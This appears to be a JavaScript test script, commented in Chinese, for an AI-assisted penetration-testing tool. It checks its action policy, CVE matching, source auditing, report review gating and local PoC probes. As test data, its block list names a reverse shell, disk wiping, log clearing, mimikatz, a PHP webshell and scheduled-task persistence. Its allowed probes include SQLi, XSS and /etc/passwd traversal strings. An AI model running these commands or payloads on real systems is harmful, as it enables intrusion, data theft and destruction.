/**
 * 0.7.0 纯逻辑 + 本地靶标验证（不依赖 GUI，不碰外网）。
 * 覆盖：审批弱化与红线拦截、轻量数据集、CVE 适用性、源码审计、
 * 非破坏性 PoC 真实执行、证据复核与报告生成、测试产物清理。
 */
import { build } from '../node_modules/.pnpm/esbuild@0.21.5/node_modules/esbuild/lib/main.js'
import http from 'node:http'
import os from 'node:os'
import path from 'node:path'
import fs from 'node:fs'
import { createRequire } from 'node:module'

const require = createRequire(import.meta.url)
const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'aime070-'))
const root = path.resolve('src/main')
const stubDir = path.join(tmp, 'stubs')
fs.mkdirSync(stubDir, { recursive: true })
fs.writeFileSync(path.join(stubDir, 'store.cjs'), `
  const data = { pentestRuns: [], skills: [], knowledge: [], memories: [] };
  module.exports = { store: { data, dataDir: ${JSON.stringify(path.join(tmp, 'userData'))}, save() {} } };
`)
fs.writeFileSync(path.join(stubDir, 'defaults.cjs'), `
  let n = 0; module.exports = { uid: (p) => p + (++n) };
`)
const stubPlugin = {
  name: 'stub',
  setup(b) {
    b.onResolve({ filter: /^\.\/store$/ }, () => ({ path: path.join(stubDir, 'store.cjs') }))
    b.onResolve({ filter: /^\.\/defaults$/ }, () => ({ path: path.join(stubDir, 'defaults.cjs') }))
  }
}
async function load(entry, useStub = false) {
  const out = path.join(tmp, path.basename(entry, '.ts') + '.cjs')
  await build({
    entryPoints: [entry], outfile: out, platform: 'node', format: 'cjs',
    bundle: true, logLevel: 'silent', plugins: useStub ? [stubPlugin] : []
  })
  delete require.cache[out]
  return require(out)
}

let pass = 0, fail = 0
function check(name, cond, extra = '') {
  if (cond) { pass++; console.log(`  PASS  ${name}`) }
  else { fail++; console.log(`  FAIL  ${name} ${extra}`) }
}
const scope = (targets, exclusions = []) => ({
  targets, exclusions, authorizedBy: 'probe', authorizedAt: '', confirmed: true
})

/* ============ 1. 动作策略：默认放行 + 红线硬阻断 ============ */
console.log('=== 1. 动作策略与红线 ===')
const policy = await load(path.resolve('src/shared/action-policy.ts'))
check('放行 SQLi 布尔探测', policy.classifyAction("curl 'http://x/?id=1 AND 1=1--'").allowed)
check('放行短延时盲注', policy.classifyAction("curl 'http://x/?id=1 AND SLEEP(2)--'").allowed)
check('放行 XSS 无害 marker', policy.classifyAction('curl "http://x/?q=<aime-poc-123>"').allowed)
check('放行只读路径穿越', policy.classifyAction('curl "http://x/?f=../../../../etc/passwd"').allowed)
check('放行 echo 无害命令注入', policy.classifyAction('curl "http://x/?c=; echo AIME_POC_123"').allowed)
check('放行常规信息收集 nmap', policy.classifyAction('nmap -sV 127.0.0.1').allowed)
check('标记 PoC 但不拦截', policy.classifyAction('http_probe union select version()').risk === 'poc')

const redCases = [
  ['木马/病毒', 'download trojan.exe and run it'],
  ['勒索软件', '部署 ransomware 到目标'],
  ['WebShell 上传', '写入 webshell.php pass=cmd'],
  ['PHP 一句话木马', '<?php eval($_POST["x"]);?>'],
  ['破坏性删除', 'rm -rf / --no-preserve-root'],
  ['格式化磁盘', 'format C: /q'],
  ['删库', 'DROP TABLE users'],
  ['清除日志', 'wevtutil cl Security'],
  ['DDoS', 'hping3 --flood --syn target'],
  ['横向移动', 'psexec \\\\dc01 -u admin cmd'],
  ['凭据窃取工具', 'mimikatz sekurlsa::logonpasswords'],
  ['反弹 shell', 'nc 10.0.0.1 4444 -e /bin/sh'],
  ['持久化计划任务', 'schtasks /create /tn back /tr cmd.exe /sc onstart']
]
for (const [label, cmd] of redCases) {
  const d = policy.classifyAction(cmd)
  check(`红线拦截：${label}`, !d.allowed && !!d.category && !!d.reason, JSON.stringify(d))
}

/* ============ 2. 轻量数据集与 CVE 适用性 ============ */
console.log('=== 2. 轻量数据集 / 指纹 / CVE 适用性矩阵 ===')
const intel = await load(path.join(root, 'intel.ts'))
const fps = intel.matchFingerprints({
  header: 'server: Apache/2.4.49\nx-powered-by: PHP/7.4.0',
  body: 'whitelabel error page'
})
check('识别 Apache 2.4.49', fps.some((f) => f.component === 'apache_httpd' && f.version === '2.4.49'), JSON.stringify(fps))
check('识别 PHP 7.4.0', fps.some((f) => f.component === 'php' && f.version === '7.4.0'))
check('识别 Spring Boot', fps.some((f) => f.component === 'spring_boot'))
const matrix = intel.buildCveMatrix(fps)
check('Apache 2.4.49 命中 CVE-2021-41773', matrix.some((m) => m.cve === 'CVE-2021-41773' && m.applicability === 'hit'), JSON.stringify(matrix))
check('版本未知标存疑而非命中', intel.buildCveMatrix([{ name: 'Apache', component: 'apache_httpd' }]).every((m) => m.applicability === 'uncertain'))
check('不适用组件不误报', !intel.buildCveMatrix([{ name: 'Nginx', component: 'nginx', version: '1.24.0' }]).some((m) => m.cve === 'CVE-2021-41773'))
check('检索方法论有结果', intel.searchIntel('适用性 矩阵').includes('适用性'))
check('检索 CVE 有结果', intel.searchIntel('CVE-2021-44228').includes('Log4Shell'))
check('检索 PoC 目录有结果', intel.searchIntel('xss_marker').includes('marker'))
const ds = intel.listDatasets()
check('内置 5 类轻量数据集', ds.length === 5, JSON.stringify(ds.map((d) => d.id)))
const totalBytes = ['fingerprints.json', 'cve-index.json', 'wordlists.json', 'methodology.json', 'poc-catalog.json']
  .reduce((n, f) => n + fs.statSync(path.join(root, 'datasets', f)).size, 0)
check('内置数据集总量 < 12MB', totalBytes < 12 * 1024 * 1024, `${totalBytes} bytes`)
const totalEntries = ds.reduce((n, d) => n + d.count, 0)
check('内置数据集不少于 10000 条', totalEntries >= 10000, `${totalEntries} 条`)
check('NVD 近年 CVE 已入库', !!intel.getCveEntry('CVE-2026-144230'), 'CVE-2026-144230')
check('检测规则索引已加载', intel.DETECTION_INDEX.length >= 10000, `${intel.DETECTION_INDEX.length} 条`)
check('数据集审查拒绝私钥', !intel.reviewDatasetText('-----BEGIN RSA PRIVATE KEY-----\nabc').ok)
check('数据集审查拒绝可执行代码', !intel.reviewDatasetText('<?php eval($_POST["x"]);?>').ok)
check('数据集审查放行结构化文本', intel.reviewDatasetText('{"rules": ["nginx", "apache"]}').ok)

/* ============ 3. 测试产物隔离与清理 ============ */
console.log('=== 3. 测试产物留痕与一键清理 ===')
const actionLog = await load(path.join(root, 'action-log.ts'))
const outside = path.join(tmp, 'user-file.txt')
fs.writeFileSync(outside, '用户文件，不可清理')
const artifact = actionLog.writePocArtifact(path.join(tmp, 'userData'), 'probe', 'AIME_POC_SAFE')
check('探针落在 poc-artifacts 目录', artifact.includes('poc-artifacts'))
check('列出 1 个测试产物', actionLog.listArtifacts(path.join(tmp, 'userData')).length === 1)
const cleaned = actionLog.cleanupArtifacts(path.join(tmp, 'userData'))
check('一键清理删除探针', cleaned.removed === 1 && cleaned.failed.length === 0, JSON.stringify(cleaned))
check('用户文件未被触碰', fs.existsSync(outside) && fs.readFileSync(outside, 'utf8') === '用户文件，不可清理')

/* ============ 4. 源码静态审计 ============ */
console.log('=== 4. 本地源码静态审计（0day 假设起点） ===')
const audit = await load(path.join(root, 'source-audit.ts'))
const srcDir = path.join(tmp, 'src-sample')
fs.mkdirSync(srcDir, { recursive: true })
fs.writeFileSync(path.join(srcDir, 'app.js'), 'const q = "SELECT * FROM users WHERE id=" + req.query.id;\neval(req.body.code);\n')
const ar = audit.auditSource(srcDir)
check('审计识别 SQL 拼接 sink', ar.hits.some((h) => h.category === 'sqli'))
check('审计识别动态执行 sink', ar.hits.some((h) => h.category === 'rce'))
check('审计摘要可读', audit.auditDigest(ar).includes('sink 候选'))

/* ============ 5. 发现库：复核门禁与专业报告 ============ */
console.log('=== 5. 独立复核与报告生成 ===')
const fmod = await load(path.join(root, 'finding-store.ts'), true)
const run = fmod.createRun({
  taskId: 't1', title: '0.7 probe', scope: scope(['127.0.0.1']),
  reportDir: path.join(tmp, 'reports')
})
fmod.addAsset(run.id, '127.0.0.1:8080 (Apache/2.4.49)')
fmod.recordToolCall(run.id, { id: 'call_real', name: 'poc_run', args: '{}', result: 'indicated', ok: true, at: Date.now() })
fmod.upsertFinding(run.id, {
  title: '路径穿越读系统文件', severity: 'high', status: 'confirmed', target: 'http://127.0.0.1/vuln',
  type: 'lfi', detail: '验证存在', evidence: 'root:x:0:0', sourceTool: 'poc_run', toolCallId: 'call_real',
  cve: 'CVE-2021-41773', pocId: 'lfi_read', stage: 'verify'
})
fmod.upsertFinding(run.id, {
  title: '夸大结论待复核', severity: 'critical', status: 'confirmed', target: 'http://127.0.0.1/other',
  type: 'rce', detail: '无证据', evidence: 'none', sourceTool: 'poc_run', toolCallId: 'call_real', stage: 'verify'
})
fmod.reviewFinding(run.id, run.findings[0].id, 'reviewed', '证据链完整')
fmod.reviewFinding(run.id, run.findings[1].id, 'needs_review', '证据不足，禁止进报告')
fmod.appendCveMatrix(run.id, intel.buildCveMatrix(fps))
fmod.appendPocRun(run.id, { id: 'poc_1', pocId: 'lfi_read', target: 'http://127.0.0.1/vuln', verdict: 'indicated', summary: '命中 root 行', at: Date.now() })
fmod.setRetest(run.id, run.findings[0].id, { verdict: 'still_reproducible', note: '复测仍存在', testedAt: Date.now() })
const gen = fmod.generateReport(run.id)
const reportText = gen.ok ? fs.readFileSync(gen.path, 'utf8') : ''
check('报告成功生成', gen.ok, gen.message)
check('报告含 CVE 适用性矩阵', reportText.includes('官方漏洞适用性矩阵') && reportText.includes('CVE-2021-41773'))
check('报告含 toolCallId 溯源', reportText.includes('call_real'))
check('报告排除 needs_review 发现', !reportText.includes('夸大结论待复核'))
check('报告包含 PoC 验证记录', reportText.includes('lfi_read'))
check('报告包含复测状态', reportText.includes('仍可复现'))

/* ============ 6. 本地靶标：非破坏性 PoC 真实执行 ============ */
console.log('=== 6. 本地靶标 PoC 引擎 + Scope 护栏 ===')
const poc = await load(path.join(root, 'poc-engine.ts'))
const server = http.createServer((req, res) => {
  const u = new URL(req.url, 'http://127.0.0.1')
  const q = u.searchParams.get('q') || ''
  if (u.pathname === '/redirect') {
    res.writeHead(302, { Location: '/landing', 'Content-Type': 'text/html' })
    res.end('moved')
    return
  }
  if (u.pathname === '/links') {
    res.writeHead(200, { 'Content-Type': 'text/html' })
    res.end('<a href="/admin/login">admin</a><a href="http://api.example.test/v1">api</a><script src="http://cdn.example.test/a.js"></script>')
    return
  }
  if (u.pathname === '/method-echo') {
    res.writeHead(200, { 'Content-Type': 'text/plain' })
    res.end('METHOD=' + req.method)
    return
  }
  const isVuln = u.pathname === '/vuln'
  if (isVuln && /SLEEP\(2\)/i.test(q)) {
    setTimeout(() => { res.writeHead(200, { 'Content-Type': 'text/html' }); res.end('slow-response') }, 2100)
    return
  }
  let body = 'normal page with plenty of content to compare against the boolean false response'
  if (isVuln && /'1'='2/.test(q)) body = '0'
  else if (isVuln && /<aime-poc-/.test(q)) body = q
  else if (isVuln && /echo AIME_POC_/.test(q)) body = q.match(/AIME_POC_[a-z0-9]+/)?.[0] || ''
  else if (/etc\/passwd/.test(q) || /etc\/passwd/.test(u.pathname)) body = 'root:x:0:0:root:/root:/bin/bash'
  else if (isVuln && /UNION SELECT/i.test(q)) body = 'MySQL 8.0.32'
  res.writeHead(200, { 'Content-Type': 'text/html', Server: 'Apache/2.4.49' })
  res.end(body)
})
await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve))
const base = `http://127.0.0.1:${server.address().port}`
const ctx = { scope: scope(['127.0.0.1']), runId: run.id, stage: 'verify', dataDir: path.join(tmp, 'userData') }

const xss = await poc.runPoc('xss_marker', { url: `${base}/vuln?q={poc}` }, ctx)
check('xss_marker 命中回显', xss.verdict === 'indicated', JSON.stringify(xss))
const cmdi = await poc.runPoc('cmdi_marker', { url: `${base}/vuln?q={poc}` }, ctx)
check('cmdi_marker 命中 echo 标记', cmdi.verdict === 'indicated', JSON.stringify(cmdi))
const lfi = await poc.runPoc('lfi_read', { url: `${base}/vuln?q={poc}` }, ctx)
check('lfi_read 命中系统只读文件', lfi.verdict === 'indicated', JSON.stringify(lfi))
const booli = await poc.runPoc('sqli_boolean', { url: `${base}/vuln?q={poc}` }, ctx)
check('sqli_boolean 检测响应差异', booli.verdict === 'indicated', JSON.stringify(booli))
const timei = await poc.runPoc('sqli_time', { url: `${base}/vuln?q={poc}` }, ctx)
check('sqli_time 检测短延时', timei.verdict === 'indicated', timei.summary)
const union = await poc.runPoc('sqli_union_meta', { url: `${base}/vuln?q={poc}` }, ctx)
check('sqli_union_meta 读元信息', union.verdict === 'indicated', union.summary)
const cveRes = await poc.runPoc('cve_probe', { url: base, cve: 'CVE-2021-41773' }, ctx)
check('cve_probe 非破坏性特征命中', cveRes.verdict === 'indicated', cveRes.summary)
const strict = { ...(await load(path.resolve('src/shared/pentest-policy.ts'))).STRICT_PENTEST_POLICY }
const blockedScope = await poc.runPoc('xss_marker', { url: 'http://example.com/?q={poc}' }, { ...ctx, policy: strict })
check('严格模式下越界目标被边界拦截', !!blockedScope.blocked)
const looseScope = await poc.runPoc('xss_marker', { url: 'http://example.com/?q={poc}' }, ctx)
check('默认宽松模式下不做目标拦截', !looseScope.blocked, looseScope.summary)
const blockedRed = await poc.runPoc('cmdi_marker', { url: `${base}/vuln?q={poc}`, param: 'q', file: 'webshell.php <?php eval($_POST["x"]);?>' }, ctx)
check('PoC 参数含 WebShell 被红线拦截', !!blockedRed.blocked)
const wrongScope = await poc.runPoc('xss_marker', { url: `${base}/vuln?q={poc}` }, { ...ctx, scope: scope(['example.com']), policy: strict })
check('严格模式下私网目标未授权被拒（DNS 复检）', !!wrongScope.blocked, wrongScope.summary)
check('PoC 结果格式化含 toolCallId 提示', poc.formatPocResult(xss).includes('[toolCallId]'))

/* ============ 7. 工具层红线执行 ============ */
console.log('=== 7. 通用工具执行层红线 ===')
const tools = await load(path.join(root, 'tools.ts'), true)
const safeCmd = await tools.runTool('run_command', { command: 'echo AIME_POC_SAFE' }, { cwd: tmp, readonly: false })
check('无害命令正常执行', safeCmd.includes('AIME_POC_SAFE'), safeCmd)
const badCmd = await tools.runTool('run_command', { command: 'format C: /q' }, { cwd: tmp, readonly: false })
check('破坏性命令在工具层被拦截', badCmd.includes('红线拦截'), badCmd)
const dsSearch = await tools.runTool('dataset_search', { query: 'Log4Shell' }, { cwd: tmp, readonly: false })
check('通用 dataset_search 可检索 CVE 索引', dsSearch.includes('CVE-2021-44228'))

/* ============ 8. 0.8.0 可配置边界与主动跟随 ============ */
console.log('=== 8. 可配置边界与主动跟随 ===')
const cfg = await load(path.resolve('src/shared/pentest-policy.ts'))
const pt = await load(path.join(root, 'pentest-tools.ts'))
const toolCtx = { scope: scope(['127.0.0.1']), runId: run.id, stage: 'recon', policy: cfg.DEFAULT_PENTEST_POLICY }

const follow = await pt.runPentestTool('http_probe', { url: `${base}/redirect` }, toolCtx)
check('http_probe 默认自动跟随 3xx 跳转', follow.output.includes('跟随重定向') && follow.output.includes('/landing'), follow.output.slice(0, 160))

const post = await pt.runPentestTool('http_probe', { url: `${base}/method-echo`, method: 'POST', body: 'a=1' }, toolCtx)
check('http_probe 默认允许 POST 非破坏性验证', post.output.includes('METHOD=POST'), post.output.slice(0, 160))

const del = await pt.runPentestTool('http_probe', { url: `${base}/method-echo`, method: 'DELETE' }, toolCtx)
check('DELETE 默认关闭且可配置', del.output.includes('未开启'), del.output.slice(0, 120))

const links = await pt.runPentestTool('link_discover', { url: `${base}/links` }, toolCtx)
check('link_discover 抽取同域路径与关联域名', links.output.includes('/admin/login') && links.output.includes('api.example.test'), links.output.slice(0, 200))

const strictProbe = await pt.runPentestTool('http_probe', { url: 'http://example.com/' }, { ...toolCtx, policy: cfg.STRICT_PENTEST_POLICY })
check('严格模式下目标边界仍可按需开启', strictProbe.output.includes('目标边界拦截'), strictProbe.output.slice(0, 160))

const sub = await pt.runPentestTool('subdomain_probe', { domain: 'invalid-domain-for-probe.local', limit: 10 }, toolCtx)
check('subdomain_probe 可执行子域发现', sub.output.includes('子域探测 invalid-domain-for-probe.local'), sub.output.slice(0, 120))

server.close()
fs.rmSync(tmp, { recursive: true, force: true })
console.log(`\n结果：${pass} PASS / ${fail} FAIL`)
process.exit(fail > 0 ? 1 : 0)
